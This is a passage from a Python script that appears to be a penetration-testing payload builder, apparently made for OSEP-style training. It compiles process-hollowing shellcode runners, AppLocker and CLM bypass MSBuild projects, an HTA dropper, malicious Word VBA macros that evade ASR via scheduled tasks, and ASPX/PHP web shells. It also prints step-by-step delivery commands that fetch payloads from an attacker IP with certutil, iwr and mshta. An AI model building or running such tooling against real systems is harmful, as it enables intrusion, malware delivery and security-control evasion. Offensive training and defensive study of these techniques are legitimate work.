    # bytes via HTTP for the cradle to fetch.
    needs_encode = cradle_only or bool(selection)
    if needs_encode:
        try:
            enc = run_encoder(password)
        except SystemExit:
            raise
        except Exception as e:
            err(f"Encoder crashed: {e}")
            results["encoder"] = (False, str(e))
            return results

    items = list(TEMPLATES.keys()) if cradle_only else selection
    total = len(items)

    def step(label: str, fn, *args):
        info(f"[{step.idx}/{total}] {label}")
        try:
            ok_, msg = fn(*args)
        except Exception as e:
            ok_, msg = False, f"exception: {e}"
            traceback.print_exc()
        if ok_:
            ok(msg)
        else:
            err(msg)
        results[label] = (ok_, msg)
        step.idx += 1
    step.idx = 1

    if cradle_only:
        # Cradle-only: just patch IPs in cradle + delivery files (no compile).
        total = 2
        step("Patching cradle (IP/port only)",
             patch_cradle, CRADLE_TEMPLATE, ip, port,
             DELIVERY_DIR / "ps_runner_cradle.ps1")
        if enc is not None:
            step("Refreshing delivery files (encrypted.bin + keydata.txt)",
                 write_delivery_files, enc)
        return results

    for choice in selection:
        name, tpl = TEMPLATES[choice]
        if choice == "1":
            step(f"Building {name}",
                 build_cs_runner, tpl, enc, "05_aes_process_hollowing.exe")
        elif choice == "2":
            step(f"Building {name}",
                 build_cs_runner, tpl, enc, "06_aes_basic_runner.exe")
        elif choice == "3":
            step(f"Building {name} (SHELLCODE mode, self-contained)",
                 build_applocker_shellcode_csproj, tpl, enc, ip, port)
        elif choice == "4":
            step(f"Building {name} (CLEAN cradle, FullLanguage runspace)",
                 build_clm_cradle_csproj, ip, port)
        elif choice == "5":
            step(f"Patching {name} (IP: {ip})",
                 patch_hta, tpl, ip, port)
        elif choice == "6":
            step(f"Copying {name} (verbatim, no patching)",
                 copy_webshell, tpl, "basic.aspx")
        elif choice == "7":
            step(f"Patching {name} (IP: {ip}, source only)",
                 patch_installutil, tpl, ip, port)
        elif choice == "8":
            step(f"Building {name} (HTTP XOR fetch -> inline shellcode)",
                 build_vba_xor_download, tpl, ip, port)
        elif choice == "9":
            step(f"Copying {name} (verbatim, no patching)",
                 copy_webshell, tpl, "interactive.aspx")
        elif choice == "10":
            step(f"Building {name}",
                 build_vba_schtask_runner, tpl, ip, port)
        elif choice == "11":
            step(f"Building {name}",
                 build_vba_schtask_msbuild, tpl, ip, port)
        elif choice == "12":
            step(f"Copying {name} (verbatim, no patching)",
                 copy_webshell, tpl, "p0wny.php")

    # Cradle-using payloads (3, 4, 5, 7) need delivery/ on the HTTP server:
    # ps_runner_cradle.ps1 + encrypted.bin + keydata.txt.
    # 5 (HTA) fetches clm_bypass_msbuild.csproj which then pulls the cradle;
    # 7 (InstallUtil) fetches ps_runner_cradle.ps1 directly.
    # 8 (VBA XOR download) writes its own delivery blob (sc.xor) inside the
    # builder — no shared cradle.
    if any(s in ("3", "4", "5", "7") for s in selection):
        info("Preparing HTTP delivery files...")
        step("Patching ps_runner_cradle.ps1",
             patch_cradle, CRADLE_TEMPLATE, ip, port,
             DELIVERY_DIR / "ps_runner_cradle.ps1")
        step("Writing encrypted.bin + keydata.txt",
             write_delivery_files, enc)
    return results


# ─── Screen 7: summary + copy-paste cheatsheet ─────────────────────────────
def show_summary(results: dict[str, tuple[bool, str]],
                 ip: str, port: int, password: str, selection: list[str]) -> None:
    print()
    cprint(C.BC + C.B, "=" * 64)
    cprint(C.BC + C.B, "   BUILD COMPLETE")
    cprint(C.BC + C.B, "=" * 64)
    print(f"   Kali IP:    {C.B}{ip}{C.X}")
    print(f"   Password:   {C.B}{password}{C.X}")
    print(f"   HTTP Port:  {C.B}{port}{C.X}")
    print(f"   Built at:   {_dt.datetime.now():%Y-%m-%d %H:%M:%S}")
    cprint(C.BC + C.B, "=" * 64)
    print()

    exes  = [(label, msg, ok_) for label, (ok_, msg) in results.items()
             if ok_ and msg.endswith(".exe") or "Building" in label]
    csps  = [label for label in results if ".csproj" in label or "AppLocker" in label or "CLM" in label]
    vbas  = [label for label in results if "VBA" in label]
    delv  = [label for label in results if "delivery" in label.lower() or "cradle" in label.lower()]

    # ---- .EXE payloads ----
    if any(label for label in results if "Process Hollowing" in label or "Basic Runner" in label):
        print(f"{C.B}--- .EXE PAYLOADS (transfer to target, double-click) ---{C.X}\n")
        for choice in selection:
            if choice not in ("1", "2"): continue
            label = f"Building {TEMPLATES[choice][0]}"
            if label in results:
                ok_, msg = results[label]
                tag = f"{C.G}OK{C.X}" if ok_ else f"{C.R}FAIL{C.X}"
                # Extract the .exe filename from msg or template stem
                exe = TEMPLATES[choice][1].stem + ".exe"
                size = (OUTPUT_DIR / exe).stat().st_size if (OUTPUT_DIR / exe).exists() else 0
                print(f"  {exe:34s} {size:>8} bytes  {tag}")
        print()
        print("Transfer to target:")
        print(f"  {C.B}Option A — HTTP:{C.X}")
        print(f"    Kali:    cd ~/Desktop/AA-osep_toolkit_docker/docker/payload-output && python3 -m http.server {port}")
        print(f"    Target:  certutil -urlcache -f http://{ip}:{port}/05_aes_process_hollowing.exe C:\\Users\\Public\\svc.exe")
        print(f"    Target:  iwr http://{ip}:{port}/05_aes_process_hollowing.exe -OutFile C:\\Users\\Public\\svc.exe")
        print(f"  {C.B}Option B — SMB:{C.X}")
        print(f"    Kali:    cd ~/Desktop/AA-osep_toolkit_docker/docker/payload-output && impacket-smbserver share . -smb2support")
        print(f"    Target:  copy \\\\{ip}\\share\\05_aes_process_hollowing.exe C:\\Users\\Public\\svc.exe")
        print(f"  {C.B}Option C — Drag and drop (VMware only){C.X}")
        print(f"  Run:     C:\\Users\\Public\\svc.exe   (or just double-click)\n")

    # ---- .CSPROJ payloads ----
    csproj_built = any(c in selection for c in ("3", "4"))
    if csproj_built:
        print(f"{C.B}--- .CSPROJ PAYLOADS (transfer, run with MSBuild) ---{C.X}\n")
        for choice, fname, mode in (("3", "applocker_msbuild.csproj", "shellcode"),
                                    ("4", "clm_bypass_msbuild.csproj", "cradle")):
            if choice not in selection: continue
            full = OUTPUT_DIR / fname
            if full.exists():
                print(f"  {fname:34s} PATCHED ({mode} mode)  {C.G}OK{C.X}")
            else:
                print(f"  {fname:34s} {C.R}FAIL{C.X}")
        print()
        print("Transfer: same options as above (HTTP/SMB/drag-drop)\n")
        if "3" in selection:
            print(f"  {C.B}Run AppLocker bypass:{C.X}")
            print(f"    C:\\Windows\\Microsoft.NET\\Framework64\\v4.0.30319\\MSBuild.exe C:\\Users\\Public\\applocker_msbuild.csproj\n")
        if "4" in selection:
            print(f"  {C.B}Run CLM bypass (start HTTP server first!):{C.X}")
            print(f"    C:\\Windows\\Microsoft.NET\\Framework64\\v4.0.30319\\MSBuild.exe C:\\Users\\Public\\clm_bypass_msbuild.csproj\n")

    # ---- WEBSHELL / HTA / InstallUtil ----
    extra_built = any(c in selection for c in ("5", "6", "7", "9", "12"))
    if extra_built:
        print(f"{C.B}--- WEBSHELL / HTA / InstallUtil PAYLOADS ---{C.X}\n")
        if "5" in selection:
            full = OUTPUT_DIR / "hta_dropper.hta"
            tag = f"{C.G}OK{C.X}" if full.exists() else f"{C.R}FAIL{C.X}"
            print(f"  hta_dropper.hta                PATCHED (IP: {ip})  {tag}")
        if "6" in selection:
            full = OUTPUT_DIR / "basic.aspx"
            tag = f"{C.G}OK{C.X}" if full.exists() else f"{C.R}FAIL{C.X}"
            sz = full.stat().st_size if full.exists() else 0
            print(f"  basic.aspx                     COPIED ({sz} bytes, URL ?cmd= shell)  {tag}")
        if "7" in selection:
            full = OUTPUT_DIR / "installutil_bypass.cs"
            tag = f"{C.G}OK{C.X}" if full.exists() else f"{C.R}FAIL{C.X}"
            print(f"  installutil_bypass.cs          PATCHED (compile on target)  {tag}")
        if "9" in selection:
            full = OUTPUT_DIR / "interactive.aspx"
            tag = f"{C.G}OK{C.X}" if full.exists() else f"{C.R}FAIL{C.X}"
            sz = full.stat().st_size if full.exists() else 0
            print(f"  interactive.aspx               COPIED ({sz} bytes, AJAX terminal)  {tag}")
        if "12" in selection:
            full = OUTPUT_DIR / "p0wny.php"
            tag = f"{C.G}OK{C.X}" if full.exists() else f"{C.R}FAIL{C.X}"
            sz = full.stat().st_size if full.exists() else 0
            print(f"  p0wny.php                      COPIED ({sz} bytes, PHP terminal)  {tag}")
        print()
        if "5" in selection:
            print(f"  {C.B}HTA execution on target (chains to MSBuild + cradle):{C.X}")
            print(f"    mshta.exe http://{ip}:{port}/hta_dropper.hta")
            print(f"    (HTA pulls clm_bypass_msbuild.csproj, runs MSBuild)\n")
        if "6" in selection:
            print(f"  {C.B}basic.aspx (URL one-shot ?cmd= shell):{C.X}")
            print(f"    Upload to web root via your CMS upload page, then browse:")
            print(f"    http://target/basic.aspx?cmd=whoami\n")
        if "7" in selection:
            print(f"  {C.B}InstallUtil bypass (compile on target with csc.exe):{C.X}")
            print(f"    csc.exe /target:library /out:bypass.exe installutil_bypass.cs")
            print(f"    C:\\Windows\\Microsoft.NET\\Framework64\\v4.0.30319\\InstallUtil.exe /U bypass.exe\n")
        if "9" in selection:
            print(f"  {C.B}interactive.aspx (AJAX terminal):{C.X}")
            print(f"    Same — upload via CMS, then browse to the file for an AJAX terminal:")
            print(f"    http://target/interactive.aspx\n")
        if "12" in selection:
            print(f"  {C.B}p0wny.php (PHP interactive terminal):{C.X}")
            print(f"    Upload to web root, browse to it for an interactive PHP terminal:")
            print(f"    http://target/p0wny.php\n")

    # ---- VBA XOR download (option 8) — PROVEN WORKING ----
    if "8" in selection:
        full = DELIVERY_DIR / "vba_xor_download.vba"
        blob = DELIVERY_DIR / "sc.xor"
        tag = f"{C.G}OK{C.X}" if full.exists() else f"{C.R}FAIL{C.X}"
        sz = full.stat().st_size if full.exists() else 0
        bsz = blob.stat().st_size if blob.exists() else 0
        print(f"{C.B}--- VBA XOR DOWNLOAD (HTTP fetch + inline shellcode) ---{C.X}\n")
        print(f"  vba_xor_download.vba           {sz:>8} bytes  {tag}")
        print(f"  sc.xor                         {bsz:>8} bytes\n")
        # Extract XOR key from the build result message for the reminder.
        label_xor = f"Building {TEMPLATES['8'][0]} (HTTP XOR fetch -> inline shellcode)"
        msg_xor = results.get(label_xor, (False, ""))[1]
        m_key = re.search(r'XOR key: (&H[0-9A-F]{2})', msg_xor)
        if m_key:
            print(f"  {C.B}XOR key:{C.X} {m_key.group(1)}\n")
        print(f"  {C.B}Steps:{C.X}")
        print( "    1. cd ~/Desktop/AA-osep_toolkit_docker/docker/payload-output")
        print(f"       python3 -m http.server {port}")
        print( "    2. On Windows: open vba_xor_download.vba, paste into")
        print( "       Build DOCM.bat (Alt+F11 -> ThisDocument), save as .docm")
        print( "    3. Reopen on target -> Enable Content -> beacon spawns inside WINWORD\n")

    # ---- VBA scheduled-task runner (option 10) — ASR-proof via svchost.exe ----
    if "10" in selection:
        full = DELIVERY_DIR / "vba_schtask_runner.vba"
        tag = f"{C.G}OK{C.X}" if full.exists() else f"{C.R}FAIL{C.X}"
        sz = full.stat().st_size if full.exists() else 0
        label_st = f"Building {TEMPLATES['10'][0]}"
        msg_st = results.get(label_st, (False, ""))[1]
        m_exe = re.search(r'EXE: (\S+);', msg_st)
        exe_name = m_exe.group(1) if m_exe else "<exe>"
        print(f"{C.B}--- VBA SCHTASK RUNNER (Schedule.Service COM, ASR-proof) ---{C.X}\n")
        print(f"  vba_schtask_runner.vba         {sz:>8} bytes  {tag}\n")
        print(f"  {C.B}How it works:{C.X}")
        print( "    Creates a Windows scheduled task via COM that fires 5s after Word opens.")
        print( "    The task runs under svchost.exe (NOT Office) — ASR child-process rules")
        print( "    don't trip, and the beacon survives even if Word is killed instantly.\n")
        print(f"  {C.B}Steps:{C.X}")
        print(f"    1. Make sure {exe_name} is in /output/ (build option 1 or 2 first)")
        print( "    2. Start HTTP server:")
        print( "       cd ~/Desktop/AA-osep_toolkit_docker/docker/payload-output")
        print(f"       python3 -m http.server {port}")
        print( "    3. On Windows: paste vba_schtask_runner.vba into Word macro editor")
        print( "       (Alt+F11 -> ThisDocument), save as .doc (Word 97-2003), NOT .docm")
        print( "    4. Reopen on target -> Enable Content -> task fires 5s later under svchost\n")

    # ---- VBA schtask + MSBuild (option 11) — AppLocker + CLM bypass, no PowerShell ----
    if "11" in selection:
        full = DELIVERY_DIR / "vba_schtask_msbuild.vba"
        tag = f"{C.G}OK{C.X}" if full.exists() else f"{C.R}FAIL{C.X}"
        sz = full.stat().st_size if full.exists() else 0
        label_sm = f"Building {TEMPLATES['11'][0]}"
        msg_sm = results.get(label_sm, (False, ""))[1]
        m_csp = re.search(r'CSPROJ: (\S+);', msg_sm)
        csp_name = m_csp.group(1) if m_csp else "<csproj>"
        print(f"{C.B}--- VBA SCHTASK + MSBUILD (AppLocker + CLM bypass, no PowerShell) ---{C.X}\n")
        print(f"  vba_schtask_msbuild.vba        {sz:>8} bytes  {tag}\n")
        print(f"  {C.B}How it works:{C.X}")
        print( "    Macro pulls a .csproj over HTTP via MSXML2 COM (no PowerShell, no URL")
        print( "    moniker), writes it to C:\\Windows\\Tasks\\update.csproj, and schedules a")
        print( "    task that fires 5s later running MSBuild.exe against it. MSBuild is a")
        print( "    signed LOLBin -> AppLocker allows it; inline-task code spins up a fresh")
        print( "    FullLanguage runspace -> CLM is bypassed. No .exe on disk, no")
        print( "    powershell.exe in the process tree.\n")
        print(f"  {C.B}Steps:{C.X}")
        print(f"    1. Make sure {csp_name} is in /output/ (build option 3 or 4 first)")
        print( "    2. Start HTTP server:")
        print( "       cd ~/Desktop/AA-osep_toolkit_docker/docker/payload-output")
        print(f"       python3 -m http.server {port}")
        print( "    3. On Windows: paste vba_schtask_msbuild.vba into Word macro editor")
        print( "       (Alt+F11 -> ThisDocument), save as .doc (Word 97-2003), NOT .docm")
        print( "    4. Reopen on target -> Enable Content -> task fires 5s later, MSBuild runs\n")

    # ---- Cradle delivery ----
    enc_path = DELIVERY_DIR / "encrypted.bin"
    cradle_path = DELIVERY_DIR / "ps_runner_cradle.ps1"
    if enc_path.exists() or cradle_path.exists():
        print(f"{C.B}--- CRADLE DELIVERY (for CLM bypass + VBA macro) ---{C.X}\n")
        if enc_path.exists():
            print(f"  encrypted.bin                  {enc_path.stat().st_size} bytes")
            print( "  keydata.txt                    password|iterations|salt_hex|iv_hex")
        else:
            print(f"  encrypted.bin                  {C.R}MISSING{C.X}")
        if cradle_path.exists():
            print(f"  ps_runner_cradle.ps1           PATCHED (IP: {ip})\n")
        else:
            print(f"  ps_runner_cradle.ps1           {C.R}MISSING{C.X}\n")
        print(f"  {C.B}Start HTTP server (REQUIRED for CLM bypass + VBA macro):{C.X}")
        print(f"    cd ~/Desktop/AA-osep_toolkit_docker/docker/payload-output")
        print(f"    python3 -m http.server {port}\n")
        print(f"  {C.B}Test it works:{C.X}")
        print(f"    curl http://{ip}:{port}/ps_runner_cradle.ps1 | head -5\n")

    cprint(C.BC + C.B, "=" * 64)


# ─── Build log + config ────────────────────────────────────────────────────
def write_build_log(results, ip, port, password,
                    shellcode_size, selection) -> None:
    OUTPUT_DIR.mkdir(parents=True, exist_ok=True)
    ts = _dt.datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    lines = [
        f"=== BUILD {ts} ===",
        f"IP:        {ip}",
        f"Password:  {password}",
        f"HTTP:      {port}",
        f"Shellcode: {SHELLCODE} ({shellcode_size} bytes)",
        f"Selection: {','.join(selection)}",
        f"Payloads:",
    ]
    for label, (ok_, msg) in results.items():
        tag = "[OK]  " if ok_ else "[FAIL]"
        lines.append(f"  {tag} {label} — {msg}")
    lines.append("")  # trailing newline
    with LOG_FILE.open("a") as f:
        f.write("\n".join(lines))

    config = {
        "ip": ip, "password": password, "http_port": port,
        "timestamp": _dt.datetime.now().isoformat(timespec="seconds"),
        "shellcode_size": shellcode_size,
        "payloads_built": selection,
    }
    CONFIG_FILE.write_text(json.dumps(config, indent=2))


# ─── Screen 8: post-build menu ─────────────────────────────────────────────
def post_menu(ip: str, port: int) -> None:
    while True:
        print()
        print("What next?")
        print(f"  [1] Start HTTP server (port {port}, serves /output/)")
        print("  [2] Rebuild with different settings")
        print("  [3] View build log")
        print("  [4] Exit")
        ans = ask("Choice", "4").strip()
        if ans == "1":
            warn(f"Serving {DELIVERY_DIR} on port {port} — Ctrl+C to stop.")
            try:
                subprocess.run(["python3", "-m", "http.server", str(port)],
                               cwd=str(DELIVERY_DIR))
            except KeyboardInterrupt:
                print()
        elif ans == "2":
            return  # caller restarts the loop
        elif ans == "3":
            if LOG_FILE.exists():
                print(); print(LOG_FILE.read_text())
            else:
                warn("No build log yet.")
        elif ans == "4":
            return
        else:
            err(f"Invalid choice: {ans!r}")


# ─── Top-level orchestration ──────────────────────────────────────────────
def main() -> int:
    while True:
        banner()
        size = check_shellcode()
        ip = select_ip()
        port = select_http_port()
        password = select_password()
        selection = select_payloads()
        maybe_clean_output()

        try:
            results = run_build(selection, ip, port, password)
        except KeyboardInterrupt:
            print()
            warn("Build interrupted. Partial output may exist in /output/")
            return 1

        write_build_log(results, ip, port, password, size, selection)
        show_summary(results, ip, port, password, selection)
        post_menu(ip, port)

        # Exited post-menu — either Rebuild ([3]) or Exit ([5]).
        if not ask_yn("Run another build?", "N"):
            return 0


if __name__ == "__main__":
    try:
        sys.exit(main())
    except KeyboardInterrupt:
        print()
        warn("Interrupted by user.")
        sys.exit(130)
